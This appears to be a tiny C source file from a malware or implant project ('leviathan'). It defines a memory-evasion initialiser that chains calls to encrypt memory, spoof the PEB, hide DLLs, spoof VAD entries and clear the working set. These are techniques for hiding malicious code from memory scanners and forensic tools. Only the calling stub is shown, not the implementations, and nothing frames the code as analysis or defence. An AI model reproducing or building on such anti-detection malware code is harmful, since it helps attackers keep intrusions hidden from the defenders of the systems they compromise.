#include "../include/leviathan.h"
void memory_evasion_init(void){mf_encrypt_memory();mf_spoof_peb();mf_hide_dlls();mf_spoof_vad();mf_clear_working_set();}
